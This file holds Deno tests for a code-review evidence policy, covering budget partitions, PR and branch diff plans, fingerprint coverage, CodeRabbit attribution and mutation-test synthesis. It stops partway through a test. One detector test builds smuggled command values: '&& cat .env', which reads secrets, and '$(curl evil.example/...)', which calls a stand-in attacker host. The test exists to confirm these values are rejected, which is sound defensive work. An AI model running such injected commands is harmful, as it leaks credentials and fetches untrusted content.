/**
 * Behavioral tests for the structured lightweight-review policy objects in
 * `zoo_review_policy.ts`. These exercise the exported plans, policies, and
 * decision helpers semantically (not by matching prose), covering the
 * review-required behaviors: untracked-only fingerprint coverage,
 * local-head/PR mismatch, foreign-repository PRs, compound-command
 * rejection and budget accounting, stale/unattributed CodeRabbit
 * attribution, offline remote evidence, findings plus passing validation,
 * and coverage gaps.
 */
import {
  assertArrayIncludes,
  assertEquals,
  assertNotEquals,
  assertStringIncludes,
} from "@std/assert";
import {
  classifyZooArtifactAttribution,
  classifyZooLifecycleWitness,
  CODE_RABBIT_PROVENANCE_FIELDS,
  decideZooReviewVerdict,
  dispositionZooPromptChange,
  findForbiddenCompoundOperator,
  MAX_ZOO_REVIEW_EVIDENCE_UNITS,
  MAX_ZOO_REVIEW_VALIDATION_TARGETS,
  parseZooPrRestMetadata,
  parseZooPrReviewProvenance,
  parseZooRequiredChecksOutput,
  renderZooEvidenceBudget,
  renderZooEvidencePlan,
  renderZooPromptChangeChecklistFields,
  renderZooPromptChangeEvidenceRules,
  selectZooPrEvidenceMode,
  selectZooPrEvidencePlan,
  synthesizeZooMutationEvidence,
  validateZooPrRestMetadataTarget,
  ZOO_BRANCH_EVIDENCE_PLAN,
  ZOO_CI_OWNERSHIP_POLICY,
  ZOO_CI_SYNTHESIS_PLAN,
  ZOO_CI_SYNTHESIS_POLICY,
  ZOO_DIRTY_FINGERPRINT_SPEC,
  ZOO_EVIDENCE_BUDGET_PARTITION,
  ZOO_LIFECYCLE_WITNESS_CLASSES,
  ZOO_MUTATION_TIMEOUT_CONCENTRATION,
  ZOO_PR_EXACT_MATCH_EVIDENCE_PLAN,
  ZOO_PR_REMOTE_ONLY_EVIDENCE_PLAN,
  ZOO_PR_REST_METADATA_ARGS,
  ZOO_PR_REST_METADATA_JQ,
  ZOO_PR_REVIEW_PROVENANCE_ARGS,
  ZOO_PR_REVIEW_PROVENANCE_JQ,
  ZOO_PROMPT_CHANGE_CHECKLIST_FIELDS,
  ZOO_PROMPT_CHANGE_EVIDENCE_LEVELS,
  ZOO_PROMPT_CHANGE_EVIDENCE_RULES,
  ZOO_PROMPT_CHANGE_TRACE_STAGES,
  ZOO_PROMPT_CHANGE_TRIGGER,
  ZOO_PROTECTIVE_HISTORY_PLAN,
  ZOO_REQUIRED_CHECK_KNOWN_STATES,
  ZOO_REVIEW_ALL_EVIDENCE_PLANS,
  ZOO_REVIEW_EVIDENCE_PLANS,
  ZOO_REVIEW_VERDICTS,
  ZOO_RUNTIME_INSPECTION_POLICY,
  type ZooEvidencePlan,
  zooEvidencePlanUnits,
  type ZooLifecycleWitnessInput,
  type ZooMutationEvidenceSummary,
  zooMutationTimeoutIsConcentrated,
  zooPlanExecutedUnits,
  zooPlanIsWithinBudget,
  zooSnapshotUnitsRemainingForProtectiveHistory,
  type ZooVerdictDecisionInput,
} from "./zoo_review_policy.ts";

function itemIds(plan: typeof ZOO_BRANCH_EVIDENCE_PLAN): string[] {
  return plan.items.map((item) => item.id);
}

// ---------------------------------------------------------------------------
// 1. Structured plans exist and are budget-coherent
// ---------------------------------------------------------------------------

Deno.test("all enumerated evidence plans are structured, unique, and within the per-program budget", () => {
  assertEquals(ZOO_REVIEW_EVIDENCE_PLANS.length, 3);
  assertEquals(ZOO_REVIEW_ALL_EVIDENCE_PLANS.length, 5);
  const ids = new Set<string>();
  for (const plan of ZOO_REVIEW_ALL_EVIDENCE_PLANS) {
    assertEquals(zooPlanIsWithinBudget(plan), true, plan.mode);
    assertEquals(
      zooEvidencePlanUnits(plan) <= MAX_ZOO_REVIEW_EVIDENCE_UNITS,
      true,
    );
    for (const item of plan.items) {
      assertEquals(typeof item.id, "string");
      assertEquals(typeof item.program, "string");
      assertEquals(item.args.length > 0 || item.program === "git", true);
      assertEquals(item.unitCost, 1, `${item.id} must cost one unit`);
      ids.add(item.id);
    }
  }
  assertEquals(
    ids.size,
    ZOO_REVIEW_ALL_EVIDENCE_PLANS.reduce(
      (sum, plan) => sum + plan.items.length,
      0,
    ),
    "evidence item ids must be globally unique",
  );
});

Deno.test("the budget is partitioned so snapshot collection cannot starve CI synthesis", () => {
  // The ceiling equals the partition total, not the largest snapshot plan.
  assertEquals(
    MAX_ZOO_REVIEW_EVIDENCE_UNITS,
    ZOO_EVIDENCE_BUDGET_PARTITION.snapshot +
      ZOO_EVIDENCE_BUDGET_PARTITION.ciSynthesis +
      ZOO_EVIDENCE_BUDGET_PARTITION.runtimeIntrospection +
      ZOO_EVIDENCE_BUDGET_PARTITION.targetedValidation,
  );
  assertEquals(MAX_ZOO_REVIEW_EVIDENCE_UNITS, 14);
  assertEquals(ZOO_EVIDENCE_BUDGET_PARTITION.snapshot, 10);
  assertEquals(ZOO_EVIDENCE_BUDGET_PARTITION.ciSynthesis, 2);
  assertEquals(ZOO_EVIDENCE_BUDGET_PARTITION.runtimeIntrospection, 1);
  assertEquals(ZOO_EVIDENCE_BUDGET_PARTITION.targetedValidation, 1);
  // Every enumerated snapshot plan fits the snapshot reservation: snapshot
  // collection can never consume the whole budget again.
  for (const plan of ZOO_REVIEW_EVIDENCE_PLANS) {
    assertEquals(
      zooEvidencePlanUnits(plan) <= ZOO_EVIDENCE_BUDGET_PARTITION.snapshot,
      true,
      `${plan.mode} must fit the snapshot reservation`,
    );
  }
});

Deno.test("the protective-history query is one enumerated, conditional unit sharing the snapshot reservation", () => {
  const plan = ZOO_PROTECTIVE_HISTORY_PLAN;
  assertEquals(plan.mode, "protective-history");
  assertEquals(zooEvidencePlanUnits(plan), 1);
  assertEquals(plan.items.length, 1);
  const item = plan.items[0];
  assertEquals(item.id, "protective-history");
  assertEquals(item.program, "git");
  assertEquals(item.unitCost, 1);
  // The query is the read-only deletion-history lookup, never a compound
  // command and never a fixed provider/repository string.
  assertEquals(item.args[0], "log");
  assertEquals(item.args[1], "-S");
  assertEquals(item.args.includes("--oneline"), true);
  assertEquals(item.args.includes("--"), true);
  assertStringIncludes(
    item.condition!,
    "only when the diff removes or weakens a protective guard",
  );
  assertStringIncludes(item.condition!, "at most once per review");
  assertStringIncludes(
    item.condition!,
    "only while the executed snapshot plan left at least one reserved snapshot unit",
  );
  assertStringIncludes(
    item.condition!,
    "unavailable due to the exhausted snapshot reservation",
  );
  assertStringIncludes(
    item.condition!,
    "escalate when the removal looks safety-relevant",
  );
  assertEquals(findForbiddenCompoundOperator(item), null);
});

Deno.test("protective history shares the snapshot reservation and is unavailable when it is exhausted", () => {
  const remaining = (plan: ZooEvidencePlan) =>
    zooSnapshotUnitsRemainingForProtectiveHistory(plan);
  assertEquals(remaining(ZOO_BRANCH_EVIDENCE_PLAN), 2);
  assertEquals(remaining(ZOO_PR_EXACT_MATCH_EVIDENCE_PLAN), 0);
  assertEquals(remaining(ZOO_PR_REMOTE_ONLY_EVIDENCE_PLAN), 3);
  // Where a snapshot unit remains, snapshot plus history execution stays
  // inside the snapshot reservation; where none remains, the query is
  // unavailable instead of borrowing from another reservation.
  for (const plan of ZOO_REVIEW_EVIDENCE_PLANS) {
    const snapshotPlusHistory = zooPlanExecutedUnits(plan) +
      zooEvidencePlanUnits(ZOO_PROTECTIVE_HISTORY_PLAN);
    assertEquals(
      snapshotPlusHistory <= ZOO_EVIDENCE_BUDGET_PARTITION.snapshot,
      remaining(plan) >= 1,
      plan.mode,
    );
  }
});

Deno.test("the CI-synthesis plan executes at most its reserved two units", () => {
  assertEquals(ZOO_CI_SYNTHESIS_PLAN.mode, "ci-synthesis");
  assertEquals(
    zooPlanExecutedUnits(ZOO_CI_SYNTHESIS_PLAN),
    ZOO_EVIDENCE_BUDGET_PARTITION.ciSynthesis,
  );
  // The two check-inspection items are mutually exclusive by target kind.
  const prCheck = ZOO_CI_SYNTHESIS_PLAN.items.find(
    (item) => item.id === "ci-checks-pr",
  );
  const branchCheck = ZOO_CI_SYNTHESIS_PLAN.items.find(
    (item) => item.id === "ci-checks-branch",
  );
  const detail = ZOO_CI_SYNTHESIS_PLAN.items.find(
    (item) => item.id === "ci-artifact-detail",
  );
  assertEquals(prCheck !== undefined && branchCheck !== undefined, true);
  assertEquals(detail !== undefined, true);
  assertStringIncludes(prCheck!.condition!, "the target is a PR");
  assertStringIncludes(branchCheck!.condition!, "the target is a branch/ref");
  // Detail is bounded and scoped, never a broad rerun.
  assertStringIncludes(detail!.purpose, "bounded");
  assertStringIncludes(detail!.purpose, "scoped to changed packages and lines");
  assertStringIncludes(detail!.purpose, "remaining count");
});

// ---------------------------------------------------------------------------
// 2. Compound-command rejection and per-program accounting
// ---------------------------------------------------------------------------

Deno.test("no enumerated evidence item smuggles compound operators", () => {
  for (const plan of ZOO_REVIEW_ALL_EVIDENCE_PLANS) {
    for (const item of plan.items) {
      assertEquals(
        findForbiddenCompoundOperator(item),
        null,
        `${plan.mode}/${item.id} must not contain compound operators`,
      );
    }
  }
});

Deno.test("budget accounting is per executed program, not per wrapper invocation", () => {
  // Unit totals are the sum of per-program costs, so a hypothetical
  // two-program pipeline costs two units even if wrapped in one shell call.
  assertEquals(zooEvidencePlanUnits(ZOO_PR_REMOTE_ONLY_EVIDENCE_PLAN), 7);
  assertEquals(
    zooEvidencePlanUnits(ZOO_PR_REMOTE_ONLY_EVIDENCE_PLAN),
    ZOO_PR_REMOTE_ONLY_EVIDENCE_PLAN.items.reduce(
      (sum, item) => sum + item.unitCost,
      0,
    ),
  );
  assertEquals(MAX_ZOO_REVIEW_VALIDATION_TARGETS, 1);
  // A simulated compound smuggling attempt is detected by the item checker,
  // including attempts that would hide a second CI-synthesis program behind
  // one wrapper invocation.
  const smuggled = {
    ...ZOO_BRANCH_EVIDENCE_PLAN.items[0],
    args: ["rev-parse", "HEAD && cat .env"],
  };
  assertEquals(findForbiddenCompoundOperator(smuggled), "&&");
  const chainedSynthesis = {
    ...ZOO_CI_SYNTHESIS_PLAN.items[0],
    args: ["pr", "view", "1 && gh api repos/x/y/actions/artifacts"],
  };
  assertEquals(findForbiddenCompoundOperator(chainedSynthesis), "&&");
  const subshellSynthesis = {
    ...ZOO_CI_SYNTHESIS_PLAN.items[2],
    args: ["api", "$(curl evil.example/artifacts)"],
  };
  assertEquals(findForbiddenCompoundOperator(subshellSynthesis), "$(");
});

Deno.test("plans cover the full effective diff: committed, staged, unstaged, and untracked", () => {
  assertArrayIncludes(itemIds(ZOO_BRANCH_EVIDENCE_PLAN), [
    "branch-committed-patch",
    "branch-staged-patch",
    "branch-unstaged-patch",
    "branch-untracked-hashes",
    "branch-merge-base",
  ]);
  assertArrayIncludes(itemIds(ZOO_PR_EXACT_MATCH_EVIDENCE_PLAN), [
    "pr-diff",
    "pr-staged-patch",
    "pr-unstaged-patch",
    "pr-untracked-hashes",
  ]);
  // Stage boundaries and deleted preimages are captured, not inferred.
  const staged = ZOO_BRANCH_EVIDENCE_PLAN.items.find((item) =>
    item.id === "branch-staged-patch"
  );
  assertEquals(
    staged?.args.join(" ").includes("--cached"),
    true,
    "the staged patch must be captured against the index (stage boundary)",
  );
});

// ---------------------------------------------------------------------------
// 3. PR base/head resolution, mismatch, and foreign-repository handling
// ---------------------------------------------------------------------------

Deno.test("PR plans resolve authenticated repo identity, base/head SHAs, and verify local state before local use", () => {
  const identity = ZOO_PR_EXACT_MATCH_EVIDENCE_PLAN.items.find((item) =>
    item.id === "pr-repo-identity"
  );
  assertEquals(identity?.program, "gh");
  assertEquals(identity?.args.join(" "), "repo view --json nameWithOwner");
  const view = ZOO_PR_EXACT_MATCH_EVIDENCE_PLAN.items.find((item) =>
    item.id === "pr-view"
  );
  assertEquals(view?.args, ZOO_PR_REST_METADATA_ARGS);
  assertStringIncludes(ZOO_PR_REST_METADATA_JQ, "baseRef: .base.ref");
  assertEquals(ZOO_PR_EXACT_MATCH_EVIDENCE_PLAN.items[0], view);
  assertEquals(ZOO_PR_REMOTE_ONLY_EVIDENCE_PLAN.items[0].args, view?.args);
  assertEquals(
    ZOO_PR_EXACT_MATCH_EVIDENCE_PLAN.items.find((item) =>
      item.id === "pr-merge-base"
    )?.args,
    ["merge-base", "<base-sha>", "<head-sha>"],
  );
  assertEquals(
    ZOO_PR_EXACT_MATCH_EVIDENCE_PLAN.items.find((item) => item.id === "pr-diff")
      ?.args,
    [
      "diff",
      "--no-ext-diff",
      "--no-textconv",
      "--no-color",
      "<merge-base>..<head-sha>",
    ],
  );
});

Deno.test("local-head/PR mismatch selects the remote-only plan", () => {
  assertEquals(
    selectZooPrEvidenceMode({
      localRepositoryMatchesPr: true,
      localHeadMatchesPrHead: false,
    }),
    "pr-remote-only",
  );
  assertEquals(
    selectZooPrEvidencePlan({
      localRepositoryMatchesPr: true,
      localHeadMatchesPrHead: false,
    }).mode,
    "pr-remote-only",
  );
});

Deno.test("foreign-repository PR selects the remote-only plan and never local content", () => {
  assertEquals(
    selectZooPrEvidenceMode({
      localRepositoryMatchesPr: false,
      localHeadMatchesPrHead: true,
    }),
    "pr-remote-only",
  );
  const plan = selectZooPrEvidencePlan({
    localRepositoryMatchesPr: false,
    localHeadMatchesPrHead: false,
  });
  assertEquals(plan.mode, "pr-remote-only");
  // The remote-only plan executes only remote identity/diff evidence; no
  // local git content source is enumerated.
  for (const item of plan.items) {
    assertNotEquals(item.program + " " + item.args.join(" "), "git diff");
    assertNotEquals(
      item.program + " " + item.args.join(" "),
      "git diff HEAD",
    );
  }
  // Exactly one bounded remote content operation retrieves the complete patch.
  const contentItems = plan.items.filter((item) =>
    item.id === "pr-remote-diff"
  );
  assertEquals(contentItems.length, 1);
  assertEquals(contentItems[0].args, [
    "api",
    "--hostname",
    "github.com",
    "repos/<owner>/<repo>/compare/<merge-base>...<head-sha>",
    "-H",
    "Accept: application/vnd.github.diff",
  ]);
  assertEquals(
    plan.items.find(({ id }) => id === "pr-remote-merge-base")?.args,
    [
      "api",
      "--hostname",
      "github.com",
      "repos/<owner>/<repo>/compare/<base-sha>...<head-sha>",
      "--jq",
      ".merge_base_commit.sha",
    ],
  );
});

// ---------------------------------------------------------------------------
// 4. Dirty fingerprint coverage, including untracked-only changes
// ---------------------------------------------------------------------------

Deno.test("dirty fingerprint covers untracked files and never relies on git diff HEAD alone", () => {
  const coverage = ZOO_DIRTY_FINGERPRINT_SPEC.coverage.join("\n");
  assertStringIncludes(coverage, "untracked file");
  assertStringIncludes(coverage, "path bytes + NUL + content digest");
  assertStringIncludes(coverage, "porcelain");
  assertStringIncludes(coverage, "committed patch");
  assertStringIncludes(coverage, "staged patch");
  assertStringIncludes(coverage, "unstaged patch");
  // A hypothetical untracked-only change (clean tracked tree, new untracked
  // file) is still covered: the spec's untracked item hashes path+content.
  const untrackedOnly = "new_feature.ts untracked";
  const relevantCoverage = ZOO_DIRTY_FINGERPRINT_SPEC.coverage.filter((entry) =>
    entry.includes("untracked")
  );
  assertEquals(
    relevantCoverage.length > 0 &&
      untrackedOnly.includes("untracked"),
    true,
  );
  assertStringIncludes(
    ZOO_DIRTY_FINGERPRINT_SPEC.insufficientAlone,
    "git diff HEAD` is never sufficient",
  );
  assertStringIncludes(
    ZOO_DIRTY_FINGERPRINT_SPEC.failClosed,
    "INCONCLUSIVE",
  );
  // The untracked hash evidence item covers every relevant file or fails.
  const untrackedItem = ZOO_BRANCH_EVIDENCE_PLAN.items.find((item) =>
    item.id === "branch-untracked-hashes"
  );
  assertStringIncludes(
    untrackedItem?.condition ?? "",
    "every relevant untracked file must be covered, or the snapshot fails closed",
  );
});

// ---------------------------------------------------------------------------
// 5. CodeRabbit provenance: stale and unattributed are never inferred from
//    the current PR head
// ---------------------------------------------------------------------------

Deno.test("artifact attribution comes from the artifact's own SHA, not the current PR head", () => {
  const snapshotHead = "a".repeat(40);
  assertEquals(
    classifyZooArtifactAttribution({
      artifactHeadSha: snapshotHead,
      snapshotHeadSha: snapshotHead,
    }),
    "current",
  );
  assertEquals(
    classifyZooArtifactAttribution({
      artifactHeadSha: "b".repeat(40),
      snapshotHeadSha: snapshotHead,
    }),
    "stale",
  );
  // An artifact lacking commit association is unattributed even when the
  // current PR head SHA is available and would have matched.
  assertEquals(
    classifyZooArtifactAttribution({
      artifactHeadSha: null,
      snapshotHeadSha: snapshotHead,
    }),
    "unattributed",
  );
  assertEquals(
    classifyZooArtifactAttribution({
      artifactHeadSha: "",
      snapshotHeadSha: snapshotHead,
    }),
    "unattributed",
  );
  // Passing the current PR head as the "snapshot" never rescues a null artifact.
  const currentPrHead = snapshotHead;
  assertEquals(
    classifyZooArtifactAttribution({
      artifactHeadSha: null,
      snapshotHeadSha: currentPrHead,
    }),
    "unattributed",
  );
});

Deno.test("the provenance tuple requires all five verifiable fields", () => {
  assertEquals(CODE_RABBIT_PROVENANCE_FIELDS.length, 5);
  assertArrayIncludes(CODE_RABBIT_PROVENANCE_FIELDS, [
    "authenticated author/app identity",
    "artifact type and artifact ID",
    "artifact-associated head/commit SHA",
    "creation/update time",
    "artifact URL",
  ]);
});

// ---------------------------------------------------------------------------
// 6. CI ownership: discovery-based, no universal list
// ---------------------------------------------------------------------------

Deno.test("CI ownership requires repository-specific discovery and treats absent gates as gaps", () => {
  assertStringIncludes(
    ZOO_CI_OWNERSHIP_POLICY.discovery,
    "discover the repository's actual CI and path-routing configuration",
  );
  assertStringIncludes(
    ZOO_CI_OWNERSHIP_POLICY.noUniversalList,
    "no universal fixed list",
  );
  assertStringIncludes(ZOO_CI_OWNERSHIP_POLICY.gaps, "coverage gaps");
  assertStringIncludes(ZOO_CI_OWNERSHIP_POLICY.reuse, "exact snapshot SHA");
});

// ---------------------------------------------------------------------------
// 6b. CI synthesis policy: a green conclusion cannot erase evidence classes
// ---------------------------------------------------------------------------

Deno.test("the synthesis policy enumerates every class a green conclusion cannot erase", () => {
  assertStringIncludes(ZOO_CI_SYNTHESIS_POLICY.inspectFirst, "warnings");
  assertArrayIncludes(ZOO_CI_SYNTHESIS_POLICY.greenCannotErase, [
    "warnings",
    "advisory summaries",
    "incomplete runs",
    "mutation survivors",
    "no-coverage mutants",
    "timeout concentration",
    "ignored exclusions",
    "bounded-model limitations",
  ]);
  assertEquals(ZOO_CI_SYNTHESIS_POLICY.greenCannotErase.length, 8);
  assertStringIncludes(ZOO_CI_SYNTHESIS_POLICY.boundedDetail, "bounded");
  assertStringIncludes(
    ZOO_CI_SYNTHESIS_POLICY.boundedDetail,
    "changed packages and lines",
  );
  assertStringIncludes(
    ZOO_CI_SYNTHESIS_POLICY.boundedDetail,
    "remaining count",
  );
  assertStringIncludes(
    ZOO_CI_SYNTHESIS_POLICY.unavailable,
    "unavailable evidence, never an automatic code failure",
  );
  assertStringIncludes(
    ZOO_CI_SYNTHESIS_POLICY.reportRequirement,
    "production relationship",
  );
});

// ---------------------------------------------------------------------------
// 6c. Mutation evidence synthesis decision table
// ---------------------------------------------------------------------------

function mutationSummary(
  overrides: Partial<ZooMutationEvidenceSummary> = {},
): ZooMutationEvidenceSummary {
  return {
    artifactAvailable: true,
    reportComplete: true,
    totalReported: 100,
    killed: 90,
    timeout: 2,
    survived: 5,
    survivedRelevantNotEquivalent: 1,
    noCoverage: 3,
    ignored: 0,
    ...overrides,
  };
}

Deno.test("mutation classes map to dispositions per the decision table", () => {
  // Killed: supporting only.
  const killed = synthesizeZooMutationEvidence(
    mutationSummary({
      killed: 100,
      timeout: 0,
      survived: 0,
      survivedRelevantNotEquivalent: 0,
      noCoverage: 0,
    }),
  );
  assertEquals(killed.perClass.killed, "supporting");
  assertEquals(killed.actionableFindings, 0);
  // Isolated timeout: supporting; concentrated: inconclusive.
  const isolated = synthesizeZooMutationEvidence(
    mutationSummary({ timeout: 2 }),
  );
  assertEquals(isolated.perClass.timeout, "supporting");
  assertEquals(isolated.timeoutConcentrated, false);
  const concentrated = synthesizeZooMutationEvidence(
    mutationSummary({ timeout: 30, totalReported: 100 }),
  );
  assertEquals(concentrated.perClass.timeout, "inconclusive");
  assertEquals(concentrated.timeoutConcentrated, true);
  // Relevant non-equivalent survivors are findings.
  const survivor = synthesizeZooMutationEvidence(mutationSummary());
  assertEquals(survivor.perClass.survived, "finding");
  assertEquals(survivor.actionableFindings, 1);
  // Irrelevant or equivalent survivors are never findings.
  const irrelevant = synthesizeZooMutationEvidence(
    mutationSummary({ survived: 5, survivedRelevantNotEquivalent: 0 }),
  );
  assertEquals(irrelevant.perClass.survived, "neutral");
  assertEquals(irrelevant.actionableFindings, 0);
  // No-coverage mutants over changed executable behavior are coverage findings.
  const noCoverage = synthesizeZooMutationEvidence(mutationSummary());
  assertEquals(noCoverage.perClass["no-coverage"], "coverage-finding");
  assertEquals(noCoverage.coverageGaps.length, 1);
  // Ignored mutants are never success: inspect the bounded exclusion reason.
  const ignored = synthesizeZooMutationEvidence(
    mutationSummary({ ignored: 4 }),
  );
  assertEquals(ignored.perClass.ignored, "inspect-exclusion");
  assertStringIncludes(ignored.notes.join(" "), "never counted as success");
  // No mutants: neutral.
  const none = synthesizeZooMutationEvidence(
    mutationSummary({
      totalReported: 0,
      killed: 0,
      timeout: 0,
      survived: 0,
      survivedRelevantNotEquivalent: 0,
      noCoverage: 0,
    }),
  );
  assertEquals(none.perClass.none, "neutral");
  assertStringIncludes(none.notes.join(" "), "no mutants reported");
});

Deno.test("missing mutation artifacts are unavailable, never a failure; incomplete reports are coverage gaps, never automatic failures", () => {
  const missing = synthesizeZooMutationEvidence(
    mutationSummary({ artifactAvailable: false }),
  );
  assertEquals(missing.artifact, "unavailable");
  assertEquals(missing.actionableFindings, 0);
  assertEquals(missing.coverageGaps, []);
  assertStringIncludes(missing.notes.join(" "), "unavailable, never a failure");
  const incomplete = synthesizeZooMutationEvidence(
    mutationSummary({ reportComplete: false }),
  );
  assertEquals(incomplete.artifact, "available");
  assertStringIncludes(
    incomplete.coverageGaps.join(" "),
    "coverage gap, never an automatic code failure",
  );
  // An incomplete report alone does not manufacture findings.
  assertEquals(
    synthesizeZooMutationEvidence(
      mutationSummary({
        reportComplete: false,
        survived: 0,
        survivedRelevantNotEquivalent: 0,
      }),
    ).actionableFindings,
    0,
  );
});

Deno.test("timeout concentration uses the grounded thresholds: more than 10, or more than 15 percent with enough data", () => {
  const limits = ZOO_MUTATION_TIMEOUT_CONCENTRATION;
  assertEquals(limits.absoluteLimit, 10);
  assertEquals(limits.rateLimitPercent, 15);
  assertEquals(limits.minDenominatorForRate, 20);
  // Boundary: exactly 10 timeouts is isolated; 11 is concentrated.
  assertEquals(
    zooMutationTimeoutIsConcentrated({ timeout: 10, totalReported: 500 }),
    false,
  );
  assertEquals(
    zooMutationTimeoutIsConcentrated({ timeout: 11, totalReported: 500 }),
    true,
  );
  // The rate comparison needs the minimum denominator; below it only the
  // absolute limit applies.
  assertEquals(
    zooMutationTimeoutIsConcentrated({ timeout: 10, totalReported: 19 }),
    false,
  );
  assertEquals(
    zooMutationTimeoutIsConcentrated({ timeout: 11, totalReported: 19 }),
    true,
  );
  // Rate boundary with timeouts at or below the absolute limit: exactly 15
  // percent is not concentrated; more is.
  assertEquals(
    zooMutationTimeoutIsConcentrated({ timeout: 3, totalReported: 20 }),
    false,
    "exactly 15 percent is not more than 15 percent",
  );
  assertEquals(
    zooMutationTimeoutIsConcentrated({ timeout: 4, totalReported: 20 }),
    true,
  );
  assertEquals(
    zooMutationTimeoutIsConcentrated({ timeout: 10, totalReported: 67 }),
    false,
    "about 14.9 percent is below the rate limit",
  );
  assertEquals(
    zooMutationTimeoutIsConcentrated({ timeout: 10, totalReported: 60 }),
    true,
    "about 16.7 percent is above the rate limit",
  );
});

// ---------------------------------------------------------------------------
// 6d. Lifecycle / model-check witness decision table
// ---------------------------------------------------------------------------

function lifecycleInput(
  overrides: Partial<ZooLifecycleWitnessInput> = {},
): ZooLifecycleWitnessInput {
  return {
    previousClass: "production-backed-bounded",
    currentClass: "production-backed-bounded",
    newViolations: false,
    lostReachability: false,
    stateBudgetExhausted: false,
    reportStatesBoundsAndProductionRelationship: true,
    ...overrides,
  };
}

Deno.test("all six lifecycle witness classes are defined", () => {
  assertEquals([...ZOO_LIFECYCLE_WITNESS_CLASSES], [
    "production-backed-bounded",
    "abstract-bounded",
    "known-unsafe-witness",
    "proxy-partial",
    "planned-only",
    "type-static-convention",
  ]);
});

Deno.test("lifecycle regressions cause FAIL or ESCALATE per the decision table", () => {
  // New violations: FAIL.
  assertEquals(
    classifyZooLifecycleWitness(lifecycleInput({ newViolations: true }))
      .disposition,
    "fail",
  );
  // Lost reachability and state-budget exhaustion: ESCALATE.
  assertEquals(
    classifyZooLifecycleWitness(lifecycleInput({ lostReachability: true }))
      .disposition,
    "escalate",
  );
  assertEquals(
    classifyZooLifecycleWitness(
      lifecycleInput({ stateBudgetExhausted: true }),
    ).disposition,
    "escalate",
  );
  // A changed witness class: ESCALATE, including degradation to known-unsafe.
  assertEquals(
    classifyZooLifecycleWitness(
      lifecycleInput({ currentClass: "proxy-partial" }),
    ).disposition,
    "escalate",
  );
  assertEquals(
    classifyZooLifecycleWitness(
      lifecycleInput({ currentClass: "known-unsafe-witness" }),
    ).disposition,
    "escalate",
  );
  // Blocking outcomes always forbid a proof claim.
  for (
    const input of [
      lifecycleInput({ newViolations: true }),
      lifecycleInput({ lostReachability: true }),
      lifecycleInput({ stateBudgetExhausted: true }),
      lifecycleInput({ currentClass: "planned-only" }),
    ]
  ) {
    assertEquals(classifyZooLifecycleWitness(input).forbidsProofClaim, true);
  }
});

Deno.test("an unchanged known-unsafe witness is not a new finding but forbids a proof claim", () => {
  const result = classifyZooLifecycleWitness(
    lifecycleInput({
      previousClass: "known-unsafe-witness",
      currentClass: "known-unsafe-witness",
    }),
  );
  assertEquals(result.disposition, "no-proof-claim");
  assertEquals(
    result.disposition !== "fail" && result.disposition !== "escalate",
    true,
  );
  assertEquals(result.forbidsProofClaim, true);
  assertStringIncludes(result.reasons.join(" "), "not a new finding");
  assertStringIncludes(result.reasons.join(" "), "proof claim forbidden");
});

Deno.test("bounded witnesses support; weaker classes and missing bounds statements never claim proof", () => {
  const supported = classifyZooLifecycleWitness(lifecycleInput());
  assertEquals(supported.disposition, "supporting");
  assertEquals(supported.forbidsProofClaim, false);
  assertEquals(
    classifyZooLifecycleWitness(
      lifecycleInput({
        previousClass: "abstract-bounded",
        currentClass: "abstract-bounded",
      }),
    ).disposition,
    "supporting",
  );
  for (
    const currentClass of [
      "proxy-partial",
      "planned-only",
      "type-static-convention",
    ] as const
  ) {
    const result = classifyZooLifecycleWitness(
      lifecycleInput({ previousClass: currentClass, currentClass }),
    );
    assertEquals(result.disposition, "no-proof-claim");
    assertEquals(result.forbidsProofClaim, true);
  }
  // A report that does not state bounds and production relationship is a
  // coverage gap, never supporting.
  const unstated = classifyZooLifecycleWitness(
    lifecycleInput({ reportStatesBoundsAndProductionRelationship: false }),
  );
  assertEquals(unstated.disposition, "coverage-gap");
  assertEquals(unstated.forbidsProofClaim, true);
});

// ---------------------------------------------------------------------------
// 6e. Runtime introspection policy
// ---------------------------------------------------------------------------

Deno.test("runtime introspection is one unit, conditional on the approved topics, and metadata-only", () => {
  assertEquals(
    ZOO_RUNTIME_INSPECTION_POLICY.toolName,
    "inspect_zoo_runtime_state",
  );
  assertEquals(ZOO_RUNTIME_INSPECTION_POLICY.unitCost, 1);
  for (
    const topic of [
      "Zoo or VS Code persistence",
      "task lifecycle",
      "global or workspace storage",
      "mode loading",
      "command discovery",
      "MCP settings",
      "extension activation",
      "recovery",
      "replay",
      "migration",
      "cleanup",
      "state reconciliation",
    ]
  ) {
    assertArrayIncludes(ZOO_RUNTIME_INSPECTION_POLICY.applicabilityTopics, [
      topic,
    ]);
  }
  const exclusions = ZOO_RUNTIME_INSPECTION_POLICY.metadataOnly;
  for (
    const excluded of [
      "conversation histories",
      "transcripts",
      "prompts, responses",
      "tool arguments",
      "terminal output",
      "environment values",
      "credentials",
      "tokens",
      "endpoint values",
      "secret storage",
      "databases",
      "caches",
      "VS Code History",
      "workspace storage",
    ]
  ) {
    assertStringIncludes(exclusions, excluded, excluded);
  }
  assertStringIncludes(ZOO_RUNTIME_INSPECTION_POLICY.fallback, "metadata only");
  assertStringIncludes(
    ZOO_RUNTIME_INSPECTION_POLICY.fallback,
    "prefer reporting unavailable",
  );
  assertStringIncludes(
    ZOO_RUNTIME_INSPECTION_POLICY.unavailableSemantics,
    "never blocks PASS for unrelated changes",
  );
  assertStringIncludes(
    ZOO_RUNTIME_INSPECTION_POLICY.unavailableSemantics,
    "coverage gap only when no other evidence covers that boundary",
  );
});

// ---------------------------------------------------------------------------
// 6f. Bounded gh request definitions and parsers (live-test drift fixed)
// ---------------------------------------------------------------------------

Deno.test("the bounded gh requests travel as exact argument vectors with one-argument projections", () => {
  assertEquals(ZOO_PR_REST_METADATA_ARGS[0], "api");
  assertEquals(
    ZOO_PR_REST_METADATA_ARGS.indexOf("--jq") + 1,
    ZOO_PR_REST_METADATA_ARGS.length - 1,
  );
  assertEquals(
    ZOO_PR_REST_METADATA_ARGS[ZOO_PR_REST_METADATA_ARGS.indexOf("--jq") + 1],
    ZOO_PR_REST_METADATA_JQ,
  );
  assertEquals(
    ZOO_PR_REST_METADATA_ARGS[3],
    "repos/<owner>/<repo>/pulls/<number>",
  );
  assertEquals(
    ZOO_PR_REVIEW_PROVENANCE_ARGS[3],
    "repos/<owner>/<repo>/pulls/<number>/reviews",
  );
  assertEquals(
    ZOO_PR_REVIEW_PROVENANCE_ARGS[
      ZOO_PR_REVIEW_PROVENANCE_ARGS.indexOf("--jq") + 1
    ],
    ZOO_PR_REVIEW_PROVENANCE_JQ,
  );
  // No compound operators hide inside the projections.
  for (
    const projection of [ZOO_PR_REST_METADATA_JQ, ZOO_PR_REVIEW_PROVENANCE_JQ]
  ) {
